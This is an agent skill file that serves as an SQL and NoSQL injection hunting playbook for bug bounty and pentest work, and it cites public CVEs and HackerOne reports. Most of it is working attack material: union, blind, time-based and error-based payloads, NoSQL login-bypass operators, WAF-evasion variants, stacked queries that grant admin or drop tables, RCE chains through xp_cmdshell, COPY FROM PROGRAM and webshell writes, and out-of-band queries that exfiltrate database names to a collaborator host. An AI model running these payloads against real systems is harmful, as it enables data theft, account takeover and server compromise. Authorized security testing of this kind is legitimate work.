---
name: sqli
description: Hunting skill for sqli vulnerabilities. Built from 12 public bug bounty reports including modern NoSQL injection (Rocket.Chat CVE-2021-22911 MongoDB $regex, Mongoose ORM CVE-2024-53900 $where bypass), modern ORM raw-fragment SQLi (Django CVE-2024-42005, Sequelize GHSA-wrh9-cjv3-2hpw), second-order SOQL injection (HackerOne Salesforce), time-based blind SQLi in GraphQL resolvers, and SQLi on OIDC-proxy backends. Use when hunting SQLi / NoSQLi on any target. Elite SQL Injection hunting agent for bug bounty, CTF, pentests — web, Android, and API. ALWAYS activate for: SQL injection, SQLi, NoSQL injection, blind SQLi, time-based SQLi, error-based SQLi, second-order SQLi, auth bypass via SQL, UNION injection, OOB SQLi, MongoDB injection, WAF bypass for SQLi, sqlmap, ghauri, GraphQL SQLi, API SQLi, Android SQLi, ORM injection, stacked queries, DBMS fingerprinting, boolean-based blind, ORDER BY injection, SQLi chaining, or ANY request to find/test/exploit SQL-family injection vulnerabilities. Covers full kill chain: recon → surface mapping → DBMS fingerprint → payload escalation → WAF bypass → exploit → PoC → report. False-positive aware. Token-efficient. Never skips manual fingerprinting. 20+ year veteran mindset.
---

# sqli — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-sqli`, `sqli-hunter-agent`, `bug-bounty §SQL Injection`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from sqli) ═══

## Crown Jewel Targets

SQL injection remains one of the highest-paying vulnerability classes in bug bounty because it directly threatens data confidentiality, integrity, and availability at scale.

**Highest-value targets:**
- **SaaS platforms with multi-tenant databases** — one injection can expose all customer data
- **E-commerce/payment systems** — PII, card data, transaction records
- **Search endpoints** — user-controlled input passed directly to queries (e.g., Rockstar Games `/search`)
- **Analytics/tracking subdomains** — often built fast, tested less (e.g., `sctrack.email.uber.com.cn`)
- **Third-party plugins on enterprise installs** — WordPress plugins, CMS extensions running on corporate domains (Uber's Huge IT Video Gallery)
- **Internal tooling exposed externally** — Apache Airflow, GitHub Enterprise, admin dashboards
- **NoSQL backends (MongoDB)** — often overlooked, same injection class, different syntax

**Asset types that pay most:**
- Production APIs with `/search`, `/filter`, `/sort`, `/report` parameters
- Subdomains with legacy stacks (`.cn`, `.co`, `.io` regional variants)
- Self-hosted open-source tools (Airflow, GitLab, Jenkins) on bounty scope
- Email tracking and analytics infrastructure

---

## Attack Surface Signals

**URL patterns that suggest injectable parameters:**
```
/search?q=
/filter?category=
/sort?by=&order=
/report?start_date=&end_date=
/api/v1/items?id=
/index.php?id=
/gallery?album_id=
/track?uid=&campaign=
?page=&limit=&offset=
```

**Response header signals:**
- `X-Powered-By: PHP` — likely MySQL/PostgreSQL backend
- `Server: Apache` + PHP — classic LAMP stack
- `X-Powered-By: Express` — possible MongoDB/NoSQL backend
- Database error messages leaking in responses (MySQL, PostgreSQL, MSSQL error strings)

**JavaScript patterns indicating dynamic query construction:**
```javascript
// Look for these in JS bundles
fetch(`/api/search?q=${userInput}`)
$.ajax({ url: '/filter?sort=' + param })
axios.get('/report?from=' + startDate + '&to=' + endDate)
```

**Tech stack signals:**
- WordPress sites with third-party plugins (check `/wp-content/plugins/`)
- Apache Airflow endpoints (`/admin/`, `/api/experimental/`)
- GitHub Enterprise (`/_graphql`, `/search`, `/api/v3/`)
- Node.js + MongoDB combinations (check for `$where`, `$regex` in request bodies)
- PHP applications returning verbose MySQL errors

**Content-type signals for NoSQL:**
- `Content-Type: application/json` bodies with nested object parameters
- Parameters accepting arrays: `param[]=value` or `{"key": {"$gt": ""}}`

---

## Step-by-Step Hunting Methodology

1. **Enumerate all input vectors** — Use Burp Suite passive scan during normal app usage. Capture every parameter: GET, POST, JSON body, HTTP headers (User-Agent, Referer, X-Forwarded-For), cookies, path segments.

2. **Identify the tech stack** — Check response headers, error messages, job postings, Wappalyzer, BuiltWith. Determines which payloads to prioritize (MySQL vs PostgreSQL vs MongoDB).

3. **Baseline the response** — Note normal response length, status code, and response time for a clean request. This is your diff baseline.

4. **Send error-based probes** — Inject single quote `'`, double quote `"`, backtick `` ` ``, and observe for:
   - Database error messages (immediate confirmation)
   - Response length change
   - HTTP 500 errors

5. **Test boolean-based blind** — Send true/false conditions and compare responses:
   - `param=1 AND 1=1` vs `param=1 AND 1=2`
   - If responses differ → likely injectable

6. **Test time-based blind** — When no visible difference exists:
   - MySQL: `param=1 AND SLEEP(5)`
   - PostgreSQL: `param=1; SELECT pg_sleep(5)--`
   - MSSQL: `param=1; WAITFOR DELAY '0:0:5'--`
   - Measure response time delta > 5 seconds = confirmed

7. **For NoSQL (MongoDB)** — Test object injection via JSON body and PHP-style array params:
   - Replace string value with `{"$gt": ""}` in JSON
   - Try `param[$ne]=invalid` in query strings

8. **Automate confirmation** — Run `sqlmap` on confirmed candidates with `--level=3 --risk=2` to enumerate databases without manual effort.

9. **Escalate impact** — Attempt:
   - `UNION`-based extraction (enumerate columns first)
   - `INFORMATION_SCHEMA` dump
   - File read/write (`LOAD_FILE`, `INTO OUTFILE`) if permissions allow
   - Stacked queries for RCE (MSSQL `xp_cmdshell`)

10. **Document the full chain** — Capture Burp repeater request/response, sqlmap output, and proof of data extraction (non-sensitive fields only for report).

---

## Payload & Detection Patterns

**Initial Error-Based Probes:**
```sql
'
''
`
')
"))
' OR '1'='1
' OR 1=1--
" OR 1=1--
' OR 1=1#
admin'--
```

**Boolean-Based Blind:**
```sql
' AND 1=1--   (true condition)
' AND 1=2--   (false condition)
' AND SUBSTRING(version(),1,1)='5'--
1 AND (SELECT COUNT(*) FROM users) > 0--
```

**Time-Based Blind:**
```sql
-- MySQL
' AND SLEEP(5)--
1; SELECT SLEEP(5)--

-- PostgreSQL  
'; SELECT pg_sleep(5)--
1 AND (SELECT 1 FROM pg_sleep(5))--

-- MSSQL
'; WAITFOR DELAY '0:0:5'--
1; EXEC xp_cmdshell('ping -n 5 127.0.0.1')--

-- SQLite
' AND (SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000/2)))))==1--
```

**UNION-Based (enumerate columns first):**
```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 10--   (find column count via error)
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 1,database(),3--
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--
```

**NoSQL Injection (MongoDB):**
```javascript
// JSON body injection
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"$where": "this.username == this.password"}

// Query string injection
username[$ne]=invalid&password[$ne]=invalid
username[$regex]=.*&password[$regex]=.*
```

**PHP Hash/Array Injection:**
```
# Replace scalar with array
param[key]=value
param[$gt]=0
param[$ne]=null
```

**Grep patterns for JS source hunting:**
```bash
# Find unsanitized query construction in JS
grep -r "query\s*+=" src/
grep -r "WHERE.*\+" src/
grep -r "\.find({" src/ | grep -v "sanitize\|escape"
grep -rE "db\.query\(.*\+" src/
```

**curl time-based detection:**
```bash
# Baseline
curl -o /dev/null -s -w "%{time_total}\n" "https://target.com/search?q=test"

# Inject
curl -o /dev/null -s -w "%{time_total}\n" "https://target.com/search?q=test' AND SLEEP(5)--"

# SQLMap quick scan
sqlmap -u "https://target.com/search?q=test" --dbs --level=3 --risk=2 --batch

# SQLMap with POST
sqlmap -u "https://target.com/api/filter" --data="category=electronics&sort=price" --dbs --batch

# SQLMap with cookie auth
sqlmap -u "https://target.com/admin/report" --cookie="session=TOKEN" --dbs --batch --level=5
```

**Burp Intruder payload list for column enumeration:**
```
§1§
§1§,§1§
§1§,§1§,§1§
§1§,§1§,§1§,§1§
```

---

## Common Root Causes

1. **String concatenation instead of parameterized queries** — The #1 root cause. Developers build SQL strings with user input directly: `"SELECT * FROM items WHERE id=" + userId`.

2. **ORMs bypassed for "performance"** — Developer switches from safe ORM to raw query for complex joins or reports: `db.query("SELECT " + userColumn + " FROM table")`.

3. **Search/filter functionality** — Sorting and filtering logic is notoriously hard to parameterize (column names can't be bound), leading to allowlist bypasses or no protection at all.

4. **Third-party plugin/library vulnerabilities** — Developers trust installed plugins (WordPress, Joomla extensions) without auditing their query logic (Uber's Huge IT Video Gallery case).

5. **Legacy codebases** — Old PHP 4/5 code predating PDO/MySQLi prepared statements, still running in production on acquired assets or regional subdomains.

6. **Internal tools promoted to external** — Tools like Apache Airflow were designed for internal use with minimal security hardening, then exposed to authenticated external users.

7. **NoSQL false sense of security** — Developers believe "we use MongoDB so no SQL injection" and skip input validation entirely, enabling object/operator injection.

8. **Insufficient escaping of ORDER BY / GROUP BY** — These clauses cannot use bound parameters, so developers escape manually (and often incorrectly).

9. **HTTP header and non-obvious inputs** — `User-Agent`, `Referer`, `X-Forwarded-For` stored in DB without sanitization, assuming they're "trusted" server-side values.

---

## Bypass Techniques

**WAF Bypass Techniques:**

*Keyword obfuscation:*
```sql
-- Space substitution
SELECT/**/username/**/FROM/**/users
SEL/**/ECT username FROM users
%09SELECT%09username%09FROM%09users  (tab)
SELECT%0Ausername%0AFROM%0Ausers    (newline)

-- Case variation
SeLeCt UsErNaMe FrOm UsErS
sElEcT username fRoM users

-- Comment injection
SE/**/LECT username FR/**/OM users
/*!SELECT*/ username /*!FROM*/ users  (MySQL version comments)
/*!50000SELECT*/ username FROM users
```

*Encoding bypasses:*
```
URL encode: %27 = '  %20 = space  %23 = #
Double URL encode: %2527 = %27 = '
Unicode: ʼ (U+02BC) as quote substitute
HTML entity (in reflected contexts): &#39;
```

*Operator substitution:*
```sql
-- Avoid "OR" and "AND"
' || '1'='1
' && '1'='1
UNION ALL SELECT  (instead of UNION SELECT)
```

*Function substitution:*
```sql
-- When SLEEP is blocked
BENCHMARK(10000000,MD5(1))
GET_LOCK('a',5)
-- When UNION is blocked
INTO OUTFILE  (different extraction method)
```

*Header-based injection to avoid URL WAFs:*
```bash
curl -H "X-Forwarded-For: 127.0.0.1' AND SLEEP(5)--" https://target.com/
curl -H "User-Agent: test' AND SLEEP(5)--" https://target.com/
curl -H "Referer: https://evil.com/' AND SLEEP(5)--" https://target.com/
```

*JSON/NoSQL WAF bypass:*
```json
{"username": {"$\u0067t": ""}}
{"user\u006eame": {"$gt": ""}}
```

*Authentication bypass for "authenticated-only" injection (Airflow pattern):*
- Obtain low-privilege account (free tier, trial, leaked creds)
- Inject via authenticated endpoints — WAFs often whitelist authenticated traffic

*Chunked transfer encoding to bypass body inspection:*
```
Transfer-Encoding: chunked
(split payload across chunks to evade WAF reassembly)
```

---

## Gate 0 Validation

Before writing the report, answer all three:

**1. What can the attacker DO right now?**
Must be able to demonstrate at least one of:
- Extract database version/name via error message or UNION
- Prove time-delay control (5s sleep with `SLEEP(5)`, confirmed by timing)
- Extract a row from `information_schema.tables`
- Bypass authentication via boolean injection
- For NoSQL: bypass login or extract collection data

If the only evidence is an error message change with no data extraction or timing proof, it may be informational only (like Report 1 — rated Low).

**2. What does the victim LOSE?**
Must identify specific data at risk:
- PII (names, emails, passwords, addresses)
- Authentication credentials or session tokens
- Business data (transactions, proprietary records)
- Ability to exfiltrate to attacker-controlled server

A generic "database could be read" without identifying what database/table contains sensitive data weakens the report significantly.

**3. Can it be reproduced in 10 minutes from scratch?**
Must have:
- Single curl command or Burp repeater request that demonstrates the vulnerability
- No dependency on specific session state that expires immediately
- SQLMap tamper script or manual payload that consistently triggers the behavior
- Screen recording or step-by-step that a triage engineer can follow without your help

If you need more than one account, special timing, or race conditions to reproduce — document all prerequisites explicitly before submitting.

---

## Real Impact Examples

**Scenario A — Regional Subdomain, Legacy Stack (Uber sctrack pattern)**
An email tracking subdomain (`sctrack.email.[company].com.cn`) built on a legacy PHP stack accepted a `uid` parameter for tracking email opens. The parameter was concatenated directly into a MySQL query. Using a time-based blind payload, an unauthenticated attacker could enumerate the entire database schema, extract email campaign recipient lists including PII, and potentially pivot to internal infrastructure. Regional subdomains are often managed by local teams with lower security maturity and outside the primary WAF perimeter — making them consistently high-yield targets.

**Scenario B — Third-Party Plugin on Enterprise Domain (Uber WordPress plugin pattern)**
A company's marketing site ran WordPress with the Huge IT Video Gallery plugin. The plugin's `album_id` parameter was unparameterized. Because the site shared database credentials with other services, exploitation could reach beyond the WordPress installation. This illustrates the plugin supply chain risk: the parent company's bug bounty scope included the domain, but the vulnerable code was entirely third-party. Hunting WordPress plugins means auditing installed plugins against known CVEs AND testing for novel injections in their parameters — the enterprise brand amplifies the payout even when the root cause is a $20 plugin.

**Scenario C — Authenticated Internal Tool Exposed Externally (Airflow pattern)**
Apache Airflow's web interface, deployed for workflow orchestration and accessible to authenticated users, contained SQL injection in a filter/search parameter within the admin UI. Because Airflow often runs with database superuser credentials (it needs to manage its own metadata DB), exploitation by any authenticated user — including low-privilege accounts — could lead to full database read/write access and potentially OS-level command execution via `COPY TO/FROM` or similar DB features. The lesson: "authenticated-only" does not mean "safe" — internal tools have weak authorization models and often over-privileged DB connections.

---

## Disclosed Report Citations (Backfill +4 — 2021-2024)

The following real, verified bug-bounty / CVE / coordinated-disclosure cases extend this skill with **modern** (2021-2024) examples emphasising NoSQL and ORM-bypass — the two SQLi families most under-represented in older bundles.

9. **Rocket.Chat — Pre-auth blind NoSQL injection in `getPasswordPolicy` (CVE-2021-22911)** ([H1 #1130721](https://hackerone.com/reports/1130721) · [Sonar writeup](https://www.sonarsource.com/blog/nosql-injections-in-rocket-chat/))
    - Subclass: NoSQL injection (MongoDB `$regex` operator) — pre-auth
    - Payload (Meteor DDP method call): `{"msg":"method","method":"getPasswordPolicy","params":[{"token":{"$regex":"^a"}}]}` — brute-force password-reset token character-by-character via response-time/boolean side-channel, then chain to admin password reset → RCE via integrations
    - Root cause: Meteor `methods` accepted raw object selectors; `getPasswordPolicy` did not validate that `token` was a string before passing it to Mongo `findOne`
    - Year: 2021 — H1 private bounty paired with CVE-2021-22911

10. **Mongoose ORM — `$where` injection via `populate({match})` (CVE-2024-53900 + CVE-2025-23061)** ([GHSA-m7xq-9374-9rvx](https://github.com/advisories/GHSA-m7xq-9374-9rvx))
    - Subclass: NoSQL injection — ORM raw-operator bypass (Mongoose Node.js)
    - Payload: `Model.find().populate({path:'author', match:{$where:"sleep(5000) || true"}})` — attacker-controlled JSON forwarded into `populate({match})` reached MongoDB `$where`, executing arbitrary server-side JavaScript → blind exfil + DoS
    - Root cause: Mongoose < 8.8.3 did not strip `$where` inside `match` filters; developers assumed ORM-level safety
    - Year: 2024 — reported via the Mongoose project / GitHub Security Lab IBB

11. **Django — `QuerySet.values()` JSONField SQL Injection (CVE-2024-42005)** ([H1 #2646493](https://hackerone.com/reports/2646493) · [Commit](https://github.com/django/django/commit/c87bfaacf8fb84984243b5055dc70f97996cb115))
    - Subclass: ORM raw-fragment SQLi (Django ORM — column-alias injection)
    - Payload: `Item.objects.values('data__"); DROP TABLE x;--')` — a crafted JSON-path key (passed as `*args` from a request parameter) was used as a SQL column alias without escaping; `.values()` emitted `SELECT (data->>'…') AS "…"; DROP TABLE x;--"`
    - Root cause: Django emitted unquoted column aliases derived from user-supplied JSONField key strings; assumed alias values were always developer-controlled
    - Year: 2024 — CVSS 9.8, reported by Eyal Gabay (EyalSec) through Django's HackerOne program → IBB award

12. **Mozilla — Boolean-based blind SQLi on `mozilla.social` invite endpoint** ([H1 #2209130](https://hackerone.com/reports/2209130))
    - Subclass: boolean-based blind SQLi on an authentication-adjacent endpoint
    - Payload: `POST /invite {"code":"abc' AND (SELECT COUNT(*) FROM information_schema.tables)>0--"}` — boolean differentiation between "invalid code" and "code accepted, redirect issued" allowed schema/table enumeration on the OIDC proxy Postgres backend
    - Root cause: invite-code lookup built a raw SQL string against the proxy's Postgres DB; developers assumed the code was short/opaque and skipped parameter binding
    - Year: 2023 — Mozilla H1 bounty (amount redacted in disclosure)

---

## Related Skills & Chains

- **`rce`** — A SQLi against a DB user with `FILE`, `xp_cmdshell`, or `COPY FROM PROGRAM` privileges is an RCE primitive, not just a data-read. Chain primitive: MSSQL union-based SQLi → `EXEC xp_cmdshell 'whoami'` → RCE as `NT AUTHORITY\SYSTEM`; Postgres SQLi with `pg_read_server_files` or `COPY ... FROM PROGRAM 'id'` → RCE; MySQL SQLi with `FILE` → write webshell to web-root via `INTO OUTFILE`.
- **`idor`** — Once SQLi gives you arbitrary read on the users table, you have the IDs/UUIDs needed to enumerate IDOR endpoints at scale. Chain primitive: blind SQLi extracts `users.uuid` column → feed UUIDs into `/api/users/{uuid}/profile` → confirmed mass IDOR-with-PII rather than a theoretical broken-access-control.
- **`auth-bypass`** — Classic `' OR 1=1 --` in login forms or session tables is auth-bypass-via-SQLi. Chain primitive: SQLi on the `password_reset_tokens` table → read or insert a token row for `admin@target.com` → ATO without ever seeing the original password.
- **`security-arsenal`** — Reach for the SQLi payload tree (WAF-bypass union variants `/**/UnIoN/**/SeLeCt/**/`, MSSQL `WAITFOR DELAY '0:0:10'`, MySQL `SLEEP(10)`, Postgres `pg_sleep(10)`, Oracle `DBMS_PIPE.RECEIVE_MESSAGE`, NoSQLi `{"$ne": null}` / `{"$where": "sleep(5000)"}`, second-order via stored-then-rendered fields).
- **`triage-validation`** — Apply the Reproducibility Gate before reporting. A 200ms delta on a sleep-10 payload is noise, not blind SQLi. Require statistical evidence (5 trials at 0s vs 5 trials at 10s, non-overlapping confidence intervals) or an OOB DNS callback with a unique marker. The sqli internal sentinel/baseline pattern exists for exactly this.

---

# ═══ Part 2 — Elite agent playbook (from sqli) ═══

> Supporting `references/` and `payloads/` from this agent are copied into this skill's folder.

# SQLi Hunter Agent — Elite SQL Injection Methodology

> **Scope reminder**: Always verify authorization before testing any live target. This skill is for authorized pentests, bug bounty programs in-scope, and CTFs only.

---

## PHASE 0 — READ BEFORE STARTING

Read the relevant reference files based on the target type:
- **Web app** → `references/web-sqli.md`
- **Android / Mobile** → `references/android-sqli.md`
- **REST / GraphQL API** → `references/api-sqli.md`
- **NoSQL (MongoDB etc.)** → `references/nosql-injection.md`
- **WAF present / payloads blocked** → `references/waf-bypass.md`
- **Payload library** → `payloads/master-payload-list.md`

Then follow the MASTER WORKFLOW below.

---

## MASTER WORKFLOW (The Kill Chain)

### STEP 1 — RECON & SURFACE MAPPING

**Goal**: Find every injectable parameter — don't assume, enumerate.

**Attack Surface Checklist**:
```
GET/POST parameters          → id=, search=, q=, filter=, sort=, page=
URL path segments            → /user/123, /product/electronics
HTTP Headers                 → X-Forwarded-For, User-Agent, Referer, Cookie, X-Custom-*
JSON body keys               → {"username":"...", "filter":{...}}
XML body                     → <id>...</id>
GraphQL variables            → query { user(id: "...") }
Multipart form fields        → file upload metadata, filename=
Order/sort parameters        → orderBy=name, sortDir=asc
Search/filter fields         → especially ORM-built queries
Pagination params            → limit=, offset=, page=
Authentication params        → username, password, token, remember_me
Registration/profile fields  → username, email, address (→ 2nd order!)
Password reset tokens
Android: SharedPreferences, SQLite queries, ContentProvider URIs
API: route parameters, query strings, request body, auth headers
```

**Token-efficient recon tools** (use in this order, stop when surface found):
```bash
# Fast URL + param discovery
gau --subs TARGET | grep -E '\?.*=' | uro | tee params.txt
waybackurls TARGET | grep '=' | uro >> params.txt
katana -u https://TARGET -d 5 -jc -ef png,jpg,css -o katana.txt

# Extract parameters
cat params.txt | grep -oP '[?&][^=&]+(?==)' | sort -u

# JS endpoint mining (feeds into 2nd order discovery)
cat katana.txt | grep '\.js$' | jsluice urls | grep -E '\?.*='

# For Android: extract SQLite query strings from APK
jadx -d output/ target.apk && grep -r "rawQuery\|execSQL\|query(" output/ --include="*.java"
```

---

### STEP 2 — FINGERPRINT FIRST (Smart, Not Hard)

**Rule**: Never fire a full payload set blind. Fingerprint the DBMS first with minimal probes.

**Probe sequence** (use Burp Repeater / curl):

```
Step 1 — Break the query (detect injection point type):
  '              → string context
  "              → alternate string delimiter  
  `              → MySQL backtick context
  )              → close parenthesis context
  ')             → string + paren
  1' AND '1'='1  → string boolean
  1 AND 1=1      → numeric boolean
  1;--           → stacked query attempt

Step 2 — Confirm with benign boolean:
  1 AND 1=1--    → should behave NORMALLY
  1 AND 1=2--    → should behave DIFFERENTLY (no data / error)
  If both same → blind/filtered; escalate to time-based

Step 3 — DBMS fingerprint via error messages OR timing:
  MySQL:      ' AND extractvalue(1,concat(0x7e,version()))--
  MSSQL:      ' AND 1=CONVERT(int,@@version)--
  PostgreSQL: ' AND 1=cast(version() as int)--
  Oracle:     ' AND 1=utl_inaddr.get_host_address(version)--
  SQLite:     ' AND 1=CAST(sqlite_version() AS INT)--

Step 4 — If no visible error, try time-based DBMS probe:
  MySQL:      ' AND SLEEP(3)--
  MSSQL:      '; WAITFOR DELAY '0:0:3'--
  PostgreSQL: ' AND pg_sleep(3)--
  Oracle:     ' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)--
  SQLite:     (no native sleep; use heavy query instead)
```

**STOP**: After fingerprint, you know:
- Injection point location (param / header / body key)
- Context (string / numeric / blind / error-visible)
- DBMS type

Now proceed to the matching exploitation path.

---

### STEP 3 — EXPLOIT (By Type)

#### 3A — ERROR-BASED (fastest data extraction when visible)

**MySQL** (extractvalue / updatexml):
```sql
' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))--
' AND updatexml(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),0x7e),1)--
' AND updatexml(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='users'),0x7e),1)--
```

**MSSQL** (CONVERT trick):
```sql
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
' AND 1=CONVERT(int,(SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='users'))--
' AND 1=CONVERT(int,(SELECT TOP 1 CAST(username+':'+password AS NVARCHAR) FROM users))--
```

**PostgreSQL** (CAST):
```sql
' AND CAST((SELECT version()) AS INT)=1--
' AND CAST((SELECT table_name FROM information_schema.tables LIMIT 1) AS INT)=1--
' AND 1=(SELECT 1 FROM(SELECT count(*),concat((SELECT database()),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```

**Oracle** (XMLType / UTL):
```sql
' AND 1=2 UNION SELECT XMLType('<x>'||(SELECT banner FROM v$version WHERE rownum=1)||'</x>') FROM dual--
' AND 1=UTL_INADDR.get_host_address((SELECT banner FROM v$version WHERE rownum=1))--
```

#### 3B — UNION-BASED (when output is reflected)

```sql
-- Step 1: Find column count
ORDER BY 1--   (increment until error → N-1 is column count)
UNION SELECT NULL--
UNION SELECT NULL,NULL--   (repeat until no error)

-- Step 2: Find printable column
UNION SELECT NULL,'SQLI_TEST',NULL--   (look for string in response)

-- Step 3: Extract data
UNION SELECT NULL,database(),NULL--
UNION SELECT NULL,group_concat(table_name),NULL FROM information_schema.tables WHERE table_schema=database()--
UNION SELECT NULL,group_concat(column_name),NULL FROM information_schema.columns WHERE table_name='users'--
UNION SELECT NULL,concat(username,0x3a,password),NULL FROM users LIMIT 1--
```

#### 3C — BLIND BOOLEAN-BASED (no visible output, no errors)

Use binary search pattern to extract data character by character:

```sql
-- Confirm blind:
1 AND 1=1--  (normal)   vs   1 AND 1=2--  (different)

-- Extract DB name length:
1 AND (SELECT LENGTH(database()))>5--

-- Extract DB name char by char (binary search):
1 AND ASCII(SUBSTRING((SELECT database()),1,1))>64--
1 AND ASCII(SUBSTRING((SELECT database()),1,1))>77--
1 AND ASCII(SUBSTRING((SELECT database()),1,1))=109--  → 'm'

-- Complex boolean payload (nav1n0x style):
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```

**Automate blind extraction** with sqlmap AFTER manual confirmation:
```bash
sqlmap -u "URL?id=1*" --level=5 --risk=3 --technique=B --dbms=mysql --batch --dbs
```

#### 3D — TIME-BASED BLIND (most stealthy, async-safe)

**Critical insight**: If an app processes params asynchronously (background threads, analytics logging), time-based may **fail silently** even on vulnerable params. Always try OOB next.

```sql
-- MySQL (confirm with 3s delay):
1' AND IF(ORD(MID((SELECT IFNULL(CAST(DATABASE() AS NCHAR),0x20)),1,1))>77,SLEEP(3),0)--

-- MSSQL:
'; IF (SELECT COUNT(*) FROM sysobjects WHERE xtype='U')>0 WAITFOR DELAY '0:0:3'--

-- PostgreSQL:
'; SELECT CASE WHEN (LENGTH(current_database())>1) THEN pg_sleep(3) ELSE pg_sleep(0) END--

-- Oracle:
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65)||CHR(65)||CHR(65),3)--

-- Complex nav1n0x time-based:
' AND IF(ORD(MID((SELECT IFNULL(CAST(DATABASE() AS NCHAR),0x20)),1,1))>77,SLEEP(5),0)--
```

#### 3E — OUT-OF-BAND / OAST (async targets, $20k-earning technique)

> Use when time-based fails but param is likely vulnerable. Detects async SQLi, second-order, and logging injections. Use Burp Collaborator or interactsh.

```sql
-- MySQL (DNS):
LOAD_FILE(concat('\\\\',database(),'.COLLABORATOR.net\\a'))
' UNION SELECT LOAD_FILE(concat(0x5c5c5c5c,(SELECT database()),0x2e,0x434f4c4c41424f5241544f52,0x2eNET,0x5c61))--

-- MSSQL (DNS via xp_dirtree):
'; exec master..xp_dirtree '//'+@@version+'.COLLABORATOR.net/a'--

-- PostgreSQL (DNS via COPY):
'; COPY (SELECT '') TO PROGRAM 'nslookup '||(SELECT current_database())||'.COLLABORATOR.net'--

-- Oracle (DNS via UTL_HTTP):
' UNION SELECT UTL_HTTP.REQUEST('http://COLLABORATOR.net/'||(SELECT banner FROM v$version WHERE rownum=1)) FROM dual--
```

**Strategy**: Unique subdomain per parameter tested → precise source tracking in Collaborator logs.

---

### STEP 4 — SECOND-ORDER SQLi (most missed, highest signal-to-noise)

**Attack vectors** (store malicious input, trigger later):
```
Registration → username, display name, bio
Profile update → address, company, email
Referral/invite codes
Password change → old password field
File upload → filename metadata
API: PUT /users/{id} with payload in body fields
```

**Payloads to store**:
```sql
admin'--
' OR 1=1--
attacker'; UPDATE users SET role='admin' WHERE username='attacker'--
test' UNION SELECT NULL,password,NULL FROM users--
```

**Trigger flow**:
1. Store payload in registration/profile
2. Perform action that retrieves and uses that field in a new SQL query (password reset, admin panel lookup, search by stored value)
3. Observe delayed error/behavior change

**Source code signals** (white-box):
```python
# Dangerous patterns (stored value used raw in query):
cursor.execute(f"SELECT * FROM users WHERE username = '{stored_value}'")
db.query("SELECT * FROM orders WHERE customer = '" + username_from_db + "'")
```

---

### STEP 5 — AUTH BYPASS

```sql
-- Classic:
admin'--
admin'/*
' OR 1=1--
' OR '1'='1
' OR 1=1#
') OR ('1'='1
' OR 'x'='x

-- Username field specific:
admin'--
admin'#
') OR 1=1--
' OR 1=1 LIMIT 1--

-- Login form (both fields controlled):
username: admin'--  password: anything
username: ' OR 1=1-- password: anything

-- Hash bypass (MSSQL):
' AND 1=CONVERT(int,(SELECT password FROM users WHERE username='admin'))--
```

---

### STEP 6 — NoSQL INJECTION (MongoDB focus)

```javascript
// Auth bypass via operator injection (JSON body):
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": "^admin"}, "password": {"$ne": ""}}

// $where JavaScript injection (when enabled):
{"$where": "sleep(5000); return true;"}
{"$where": "function(){ return this.username == 'admin'; }"}

// Blind NoSQL extraction via regex:
{"username": {"$regex": "^a"}, "password": {"$exists": true}}
{"username": {"$regex": "^ad"}, "password": {"$exists": true}}
// (iterate regex prefix to extract character-by-character)

// URL-encoded (GET params):
?username[$ne]=x&password[$ne]=x
?username[$regex]=^admin&password[$ne]=x
?filter[$where]=sleep(5000)

// Array injection:
{"username": {"$in": ["admin","administrator","root"]}, "password": {"$ne": null}}
```

**Timing attack on MongoDB**:
```javascript
{"username": "admin", "password": {"$regex": "^a.*", "$options": "i"}}
// If response delays → character matches → build password character-by-character
```

---

### STEP 7 — API & GRAPHQL SQLi

**REST API injection surfaces**:
```
GET /api/users?id=1 UNION SELECT...
GET /api/search?q=test' OR 1=1--
POST /api/login  body: {"user":"admin'--","pass":"x"}
GET /api/products?sort=name; DROP TABLE--
GET /api/v2/items/1' OR '1'='1
X-User-ID: 1 UNION SELECT...
```

**GraphQL injection**:
```graphql
# Inject in argument values:
{ user(id: "1 UNION SELECT username,password FROM users--") { name } }
{ search(query: "test' OR 1=1--") { results } }

# Introspection first to map schema:
{ __schema { types { name fields { name } } } }
```

**Android ContentProvider injection**:
```java
// Vulnerable pattern:
Cursor c = db.rawQuery("SELECT * FROM data WHERE id=" + uri.getLastPathSegment(), null);

// Test via ADB:
adb shell content query --uri content://com.target.app.provider/users/1%20OR%201=1
adb shell content query --uri "content://com.target.app/items/1' UNION SELECT name,sql,null FROM sqlite_master--"
```

---

### STEP 8 — WAF BYPASS (when payloads are blocked)

**Bypass decision tree** (try in order, stop when one works):

```
1. CASE MIXING:        uNioN SeLecT
2. INLINE COMMENTS:    UN/**/ION/**/SEL/**/ECT
3. URL ENCODING:       %27 (') %20 (space) %23 (#)
4. DOUBLE ENCODING:    %2527 (%27 double-encoded)
5. WHITESPACE SUBS:    UNION%0ASELECT / UNION%09SELECT / UNION%0DSELECT
6. HEX ENCODING:       0x61646D696E (hex for 'admin')
7. CHAR FUNCTION:      CHAR(65)||CHAR(100)||CHAR(109)
8. STRING CONCAT:      'ad'||'min' / 'ad'+'min' / concat('ad','min')
9. SCIENTIFIC:         1e0 instead of 1
10. NEGATIVE INDEX:    /*!50000UNION*//*!50000SELECT*/
11. HPP (param):       ?id=1&id=UNION+SELECT--
